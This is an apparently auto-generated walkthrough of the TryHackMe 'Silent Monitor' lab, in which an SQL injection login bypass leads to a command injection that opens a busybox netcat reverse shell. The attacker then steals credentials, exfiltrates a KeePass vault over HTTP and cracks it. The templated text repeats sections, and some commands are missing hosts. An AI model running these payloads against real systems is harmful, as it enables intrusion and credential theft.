# Silent Monitor

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-470385DBABCA1D78`
> Repository: Elyasuuuuu/write-up
> Original path: TryHackMe/Silent Monitor.md
> Source: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/Silent%20Monitor.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

CorpNet's NOC portal looks healthy — green lights, clean audit logs. Your job is to find what is really running behind the internal dashboard. Objectives: Discover the non-standard web service Bypass authentication and achieve RCE Pivot to sysadmin via leaked credentials Crack a KeePass vault and escalate to root

## Concept

CorpNet's NOC portal looks healthy — green lights, clean audit logs. Your job is to find what is really running behind the internal dashboard. Objectives: Discover the non-standard web service Bypass authentication and achieve RCE Pivot to sysadmin via leaked credentials Crack a KeePass vault and escalate to root

## Objective

Reproduce the documented solution for Silent Monitor and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reconnaissance
- Reconnaissance (command 2)
- Reconnaissance (command 3)
- Stage 1 — SQL Injection Login Bypass

## Tools

nmap, feroxbuster, dirb, curl, wget, netcat, python, john

## Phases

### recon: Reconnaissance

Add to /etc/hosts: The main site on port 5050 looks static. Directory discovery reveals /internal — a login form for the NOC dashboard.

```bash
nmap -sV -sC -p- -T4
```

**Expected:** reveals /internal — a login form for the NOC dashboard.

### recon: Reconnaissance (command 2)

Add to /etc/hosts: The main site on port 5050 looks static. Directory discovery reveals /internal — a login form for the NOC dashboard.

Documented artifact:
  silent-monitor.thm

**Expected:** reveals /internal — a login form for the NOC dashboard.

### recon: Reconnaissance (command 3)

Add to /etc/hosts: The main site on port 5050 looks static. Directory discovery reveals /internal — a login form for the NOC dashboard.

```bash
feroxbuster -u http://silent-monitor.thm:5050/ -w /usr/share/wordlists/dirb/common.txt
```

**Expected:** reveals /internal — a login form for the NOC dashboard.

### exploitation: Stage 1 — SQL Injection Login Bypass

Intercept the login POST to /internal and fuzz SQLi payloads on the username field. Working bypass: You are redirected to /internal/health and the dashboard at /internal/dashboard#audit. The audit log hints that a previous attacker used command injection with a newline on the health endpoint.

```bash
curl -c cookies.txt -X POST "http://silent-monitor.thm:5050/internal" \
  -d "username=' or 1 or '&password=x" -L
```

**Expected:** ' or 1 or '

### exploitation: Stage 2 — Command Injection → Shell as www-data

The /internal/health endpoint passes user input to a system check. Filters block common metacharacters, but a literal newline (not URL-encoded %0a in all cases) injects a second command. Start a listener: Payload (newline before the command): Submit via the health form or: Outbound connectivity is limited — use your VPN/Attack Box IP. busybox nc is required on the target. Stabilize:

```bash
penelope -p 4445
# or: nc -lvnp 4445
```

### exploitation: Stage 2 — Command Injection → Shell as www-data (command 2)

The /internal/health endpoint passes user input to a system check. Filters block common metacharacters, but a literal newline (not URL-encoded %0a in all cases) injects a second command. Start a listener: Payload (newline before the command): Submit via the health form or: Outbound connectivity is limited — use your VPN/Attack Box IP. busybox nc is required on the target. Stabilize:

Documented artifact:
busybox nc  4445 -e bash

### exploitation: Stage 2 — Command Injection → Shell as www-data (command 3)

The /internal/health endpoint passes user input to a system check. Filters block common metacharacters, but a literal newline (not URL-encoded %0a in all cases) injects a second command. Start a listener: Payload (newline before the command): Submit via the health form or: Outbound connectivity is limited — use your VPN/Attack Box IP. busybox nc is required on the target. Stabilize:

```bash
curl -b cookies.txt -X POST "http://silent-monitor.thm:5050/internal/health" \
  --data-binary $'host=127.0.0.1\nbusybox nc  4445 -e bash&check=1'
```

### lateral_movement: Stage 3 — Pivot to sysadmin

In the web root (or current working directory of the app), find secret.config: Credentials for sysadmin are inside. su from the reverse shell may fail (non-TTY); use SSH instead: User flag: ~/user.txt

```bash
find / -name 'secret.config' 2>/dev/null
cat secret.config
```

### lateral_movement: Stage 3 — Pivot to sysadmin (command 2)

In the web root (or current working directory of the app), find secret.config: Credentials for sysadmin are inside. su from the reverse shell may fail (non-TTY); use SSH instead: User flag: ~/user.txt

```bash
ssh sysadmin@silent-monitor.thm
cat ~/user.txt
```

### analysis: Stage 4 — KeePass → Root

Locate the backup database: Exfiltrate — serve from target, pull from attacker: Crack the master password: Open the vault (KeePassXC, kpcli, or keepassxc-cli) and retrieve the root password. Root flag: /root/root.txt

```bash
find / -name 'infrastructure.kdbx' 2>/dev/null
# typically under a backups/ directory
```

### analysis: Stage 4 — KeePass → Root (command 2)

Locate the backup database: Exfiltrate — serve from target, pull from attacker: Crack the master password: Open the vault (KeePassXC, kpcli, or keepassxc-cli) and retrieve the root password. Root flag: /root/root.txt

```bash
# on target
cd /path/to/backups && python3 -m http.server 8080

# on attacker
wget http://silent-monitor.thm:8080/infrastructure.kdbx
```

### analysis: Stage 4 — KeePass → Root (command 3)

Locate the backup database: Exfiltrate — serve from target, pull from attacker: Crack the master password: Open the vault (KeePassXC, kpcli, or keepassxc-cli) and retrieve the root password. Root flag: /root/root.txt

```bash
keepass2john infrastructure.kdbx > kdbx.hash
john --wordlist=/usr/share/wordlists/rockyou.txt kdbx.hash
```

## Source

- Repository: `Elyasuuuuu/write-up`
- Path: `TryHackMe/Silent Monitor.md`
- Commit: `601933df3314a85d7fd873102befe0d8d300a458`
- URL: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/Silent%20Monitor.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
